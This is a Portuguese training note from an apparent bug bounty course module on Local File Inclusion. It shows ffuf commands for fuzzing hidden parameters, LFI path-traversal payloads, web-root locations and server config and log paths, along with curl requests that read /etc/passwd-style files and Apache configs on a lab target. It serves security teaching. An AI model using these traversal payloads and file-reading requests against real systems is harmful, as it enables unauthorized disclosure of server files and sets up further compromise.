---
tipo: curso
notion_id: 1c3b843c69aa818da4bfc729f4a70b73
fonte_url: https://app.notion.com/p/1c3b843c69aa818da4bfc729f4a70b73
titulo_original: Automated Scanning
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- File Inclusion
- File Inclusion Notes
tags_originais:
- Automation
ultima_edicao_origem: '2025-03-27T17:41:10.477Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/File Inclusion/File Inclusion Notes/Automated Scanning 1c3b843c69aa818da4bfc729f4a70b73.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: File Inclusion
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Automated Scanning

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#File Inclusion|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Tags: Automation
Página: 9

**Entendendo o Fuzzing e Automatização de Testes de LFI**

É essencial compreender como os ataques de inclusão de arquivos funcionam e como podemos criar manualmente payloads avançados e usar técnicas personalizadas para alcançar a execução remota de código. Isso se deve ao fato de que, em muitos casos, para explorarmos a vulnerabilidade, pode ser necessário um payload personalizado que se adeque às configurações específicas da aplicação. Além disso, ao lidar com medidas de segurança como um WAF (Web Application Firewall) ou um firewall, precisamos aplicar nosso entendimento para ver como um payload ou caractere específico está sendo bloqueado e tentar criar um payload personalizado para contornar essa proteção.

Em muitos casos triviais, não precisamos explorar manualmente a vulnerabilidade LFI. Existem métodos automatizados que podem nos ajudar a identificar e explorar rapidamente vulnerabilidades LFI triviais. Podemos utilizar ferramentas de fuzzing para testar uma grande lista de payloads comuns de LFI e ver se algum deles funciona, ou podemos utilizar ferramentas especializadas em LFI para testar tais vulnerabilidades. É isso que discutiremos nesta seção.

---

**Fuzzing de Parâmetros**

Os formulários HTML que os usuários podem usar na interface da aplicação web tendem a ser bem testados e bem protegidos contra diferentes ataques web. No entanto, em muitos casos, a página pode ter outros parâmetros expostos que não estão vinculados a nenhum formulário HTML, e, portanto, os usuários normais nunca acessariam ou causariam danos acidentalmente através deles. É por isso que pode ser importante realizar fuzzing para parâmetros expostos, pois eles tendem a não ser tão seguros quanto os públicos.

O módulo **Attacking Web Applications with Ffuf** detalha como podemos realizar fuzzing para parâmetros GET/POST. Por exemplo, podemos fazer fuzzing da página para parâmetros GET comuns, conforme segue:

```bash
Automated Scanning
Gabriel D@htb[/htb]$ ffuf -w /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?FUZZ=value' -fs 2287
```

```bash
:: Method           : GET
:: URL              : http://<SERVER_IP>:<PORT>/index.php?FUZZ=value
:: Wordlist         : FUZZ: /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200,204,301,302,307,401,403
:: Filter           : Response size: xxx
________________________________________________

language                    [Status: xxx, Size: xxx, Words: xxx, Lines: xxx]
```

Uma vez identificamos um parâmetro exposto que não está vinculado a nenhum formulário que testamos, podemos realizar todos os testes de LFI discutidos neste módulo. Isso não é exclusivo para vulnerabilidades LFI, mas também se aplica à maioria das vulnerabilidades web discutidas em outros módulos, já que parâmetros expostos podem ser vulneráveis a qualquer outra vulnerabilidade também.

Dica: Para uma varredura mais precisa, podemos limitar nossa varredura aos parâmetros LFI mais populares encontrados neste [link](https://github.com/sectool/wordlists).

---

**Wordlists de LFI**

Até agora, neste módulo, temos criado manualmente nossos payloads de LFI para testar vulnerabilidades de LFI. Isso porque o teste manual é mais confiável e pode encontrar vulnerabilidades de LFI que podem não ser identificadas de outra forma, como discutido anteriormente. No entanto, em muitos casos, podemos querer realizar um teste rápido em um parâmetro para ver se ele é vulnerável a algum payload LFI comum, o que pode economizar tempo em aplicações web onde precisamos testar várias vulnerabilidades.

Há várias wordlists de LFI que podemos usar para essa varredura. Uma boa wordlist é o `LFI-Jhaddix.txt`, pois contém vários bypasses e arquivos comuns, facilitando a execução de vários testes de uma vez. Podemos usar essa wordlist para fazer fuzzing do parâmetro `?language=` que temos testado ao longo do módulo, conforme segue:

```bash
Automated Scanning
Gabriel D@htb[/htb]$ ffuf -w /opt/useful/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?language=FUZZ' -fs 2287
```

```bash
:: Method           : GET
:: URL              : http://<SERVER_IP>:<PORT>/index.php?FUZZ=key
:: Wordlist         : FUZZ: /opt/useful/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200,204,301,302,307,401,403
:: Filter           : Response size: xxx
________________________________________________

..%2F..%2F..%2F..%2F..%2F..%2Fetc/passwd [Status: 200, Size: 3661, Words: 645, Lines: 91]
../../../../../../../../../../../../etc/hosts [Status: 200, Size: 2461, Words: 636, Lines: 72]
...SNIP...
../../../../etc/passwd  [Status: 200, Size: 3661, Words: 645, Lines: 91]
../../../../../etc/passwd [Status: 200, Size: 3661, Words: 645, Lines: 91]
../../../../../../etc/passwd&=%3C%3C%3C%3C [Status: 200, Size: 3661, Words: 645, Lines: 91]
..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd [Status: 200, Size: 3661, Words: 645, Lines: 91]
/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd [Status: 200, Size: 3661, Words: 645, Lines: 91]
```

Como podemos ver, a varredura retornou uma série de payloads de LFI que podem ser usados para explorar a vulnerabilidade. Uma vez identificados os payloads, devemos testá-los manualmente para verificar se funcionam conforme esperado e mostram o conteúdo do arquivo incluído.

---

**Fuzzing de Arquivos do Servidor**

Além de fazer fuzzing de payloads de LFI, há diferentes arquivos do servidor que podem ser úteis em nossa exploração de LFI, portanto, seria útil saber onde esses arquivos existem e se podemos lê-los. Esses arquivos incluem: o caminho raiz da web do servidor, arquivos de configuração do servidor e logs do servidor.

**Caminho Raiz do Servidor**

Podemos precisar saber o caminho completo da raiz da web do servidor para concluir nossa exploração em alguns casos. Por exemplo, se quisermos localizar um arquivo que enviamos, mas não conseguimos acessar seu diretório `/uploads` através de caminhos relativos (por exemplo, `../../uploads`). Nesses casos, podemos precisar descobrir o caminho raiz da web do servidor para localizar nossos arquivos enviados através de caminhos absolutos em vez de caminhos relativos.

Para fazer isso, podemos realizar fuzzing para o arquivo `index.php` através de caminhos comuns de raiz da web, que podemos encontrar nesta wordlist para Linux ou nesta wordlist para Windows. Dependendo da nossa situação de LFI, podemos precisar adicionar alguns diretórios adicionais (`../../../../`), e então adicionar nosso `index.php` posteriormente.

O seguinte é um exemplo de como podemos fazer tudo isso com o `ffuf`:

```bash
Automated Scanning
Gabriel D@htb[/htb]$ ffuf -w /opt/useful/SecLists/Discovery/Web-Content/default-web-root-directory-linux.txt:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?language=../../../../FUZZ/index.php' -fs 2287
```

```bash
:: Method           : GET
:: URL              : http://<SERVER_IP>:<PORT>/index.php?language=../../../../FUZZ/index.php
:: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/default-web-root-directory-linux.txt
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200,204,301,302,307,401,403,405
:: Filter           : Response size: 2287
________________________________________________

/var/www/html/          [Status: 200, Size: 0, Words: 1, Lines: 1]
```

Como podemos ver, a varredura identificou corretamente o caminho raiz da web em (`/var/www/html/`). Também podemos usar a mesma wordlist `LFI-Jhaddix.txt` que usamos anteriormente, pois ela também contém vários payloads que podem revelar o caminho raiz. Se isso não nos ajudar a identificar o caminho raiz, então nossa melhor escolha seria ler as configurações do servidor, pois elas tendem a conter o caminho raiz e outras informações importantes, como veremos a seguir.

---

**Logs/Configurações do Servidor**

Como vimos na seção anterior, precisamos ser capazes de identificar o diretório correto de logs para realizar os ataques de envenenamento de logs que discutimos. Além disso, como acabamos de discutir, também podemos precisar ler as configurações do servidor para identificar o caminho raiz da web e outras informações importantes (como o caminho dos logs!).

Para fazer isso, também podemos usar a wordlist `LFI-Jhaddix.txt`, pois contém muitos dos caminhos de logs e configurações do servidor que podemos estar interessados. Se quisermos uma varredura mais precisa, podemos usar esta wordlist para Linux ou esta wordlist para Windows, embora não façam parte das seclists, então precisamos baixá-las primeiro. Vamos tentar a wordlist para Linux contra nossa vulnerabilidade LFI e ver o que obtemos:

```bash
Automated Scanning
Gabriel D@htb[/htb]$ ffuf -w ./LFI-WordList-Linux:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?language=../../../../FUZZ' -fs 2287
```

```bash
:: Method           : GET
:: URL              : http://<SERVER_IP>:<PORT>/index.php?language=../../../../FUZZ
:: Wordlist         : FUZZ: ./LFI-WordList-Linux
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200,204,301,302,307,401,403,405
:: Filter           : Response size: 2287
________________________________________________

/etc/hosts              [Status: 200, Size: 2461, Words: 636, Lines: 72]
/etc/hostname           [Status: 200, Size: 2300, Words: 634, Lines: 66]
/etc/login.defs         [Status: 200, Size: 12837, Words: 2271, Lines: 406]
/etc/fstab              [Status: 200, Size: 2324, Words: 639, Lines: 66]
/etc/apache2/apache2.conf [Status: 200, Size: 9511, Words: 1575, Lines: 292]
/etc/issue.net          [Status: 200, Size: 2306, Words: 636, Lines: 66]
...SNIP...
/etc/apache2/mods-enabled/status.conf [Status: 200, Size: 3036, Words: 715, Lines: 94]
/etc/apache2/mods-enabled/alias.conf [Status: 200, Size: 3130, Words: 748, Lines: 89]
/etc/apache2/envvars    [Status: 200, Size: 4069, Words: 823, Lines: 112]
/etc/adduser.conf       [Status: 200, Size: 5315, Words: 1035, Lines: 153]
```

Como podemos ver, a varredura retornou mais de 60 resultados, muitos dos quais não foram identificados com a wordlist `LFI-Jhaddix.txt`, o que nos mostra que uma varredura precisa é importante em certos casos. Agora, podemos tentar ler qualquer um desses arquivos para ver se conseguimos obter seu conteúdo. Vamos ler (`/etc/apache2/apache2.conf`), pois é um caminho conhecido para a configuração do servidor Apache:

```bash
Automated Scanning
Gabriel D@htb[/htb]$ curl http://<SERVER_IP>:<PORT>/index.php?language=../../../../etc/apache2/apache2.conf
```

```bash
::SNIP::
        ServerAdmin webmaster@localhost
        DocumentRoot /var/www/html

        ErrorLog ${APACHE_LOG_DIR}/error.log
        CustomLog ${APACHE_LOG_DIR}/access.log combined
::SNIP::
```

Como podemos ver, obtemos o caminho raiz da web e o caminho dos logs. No entanto, neste caso, o caminho dos logs está usando uma variável global do Apache (`APACHE_LOG_DIR`), que pode ser encontrada em outro arquivo que vimos acima, que é (`/etc/apache2/envvars`), e podemos lê-lo para encontrar os valores das variáveis:

```bash
Automated Scanning
Gabriel D@htb[/htb]$ curl http://<SERVER_IP>:<PORT>/index.php?language=../../../../etc/apache2/envvars
```

```bash
::SNIP::
export APACHE_RUN_USER=www-data
export APACHE_RUN_GROUP=www-data
# temporary state file location. This might be changed to /run in Wheezy+1
export APACHE_PID_FILE=/var/run/apache2$SUFFIX/apache2.pid
export APACHE_RUN_DIR=/var/run/apache2$SUFFIX
export APACHE_LOCK_DIR=/var/lock/apache2$SUFFIX
# Only /var/log/apache2 is handled by /etc/logrotate.d/apache2.
export APACHE_LOG_DIR=/var/log/apache2$SUFFIX
::SNIP::
```

Como podemos ver, a variável `APACHE_LOG_DIR` está definida como (`/var/log/apache2`), e a configuração anterior nos informou que os arquivos de log são `/access.log` e `/error.log`, que acessamos na seção anterior.

Nota: Claro, podemos simplesmente usar uma wordlist para encontrar os logs, já que várias wordlists que usamos nesta seção mostraram o local dos logs. Mas este exercício mostra como podemos passar manualmente por arquivos identificados e, em seguida, usar as informações que encontramos para identificar mais arquivos e informações importantes. Isso é bastante semelhante ao que fazemos ao ler diferentes fontes de arquivos na seção de filtros PHP, e tais esforços podem revelar informações previamente desconhecidas sobre a aplicação web, que podemos usar para explorá-la ainda mais.

---

**Ferramentas de LFI**

Finalmente, podemos utilizar várias ferramentas de LFI para automatizar grande parte do processo que temos aprendido, o que pode economizar tempo em alguns casos, mas também pode perder muitas vulnerabilidades e arquivos que poderíamos identificar através de testes manuais. As ferramentas de LFI mais comuns são LFISuite, LFiFreak e liffy. Também podemos procurar no GitHub por várias outras ferramentas e scripts de LFI, mas em geral, a maioria das ferramentas realiza as mesmas tarefas, com diferentes níveis de sucesso e precisão.

Infelizmente, a maioria dessas ferramentas não é mantida e depende do desatualizado python2, então usá-las pode não ser uma solução de longo prazo. Tente baixar qualquer uma das ferramentas acima e testá-las em qualquer um dos exercícios que usamos neste módulo para ver seu nível de precisão.
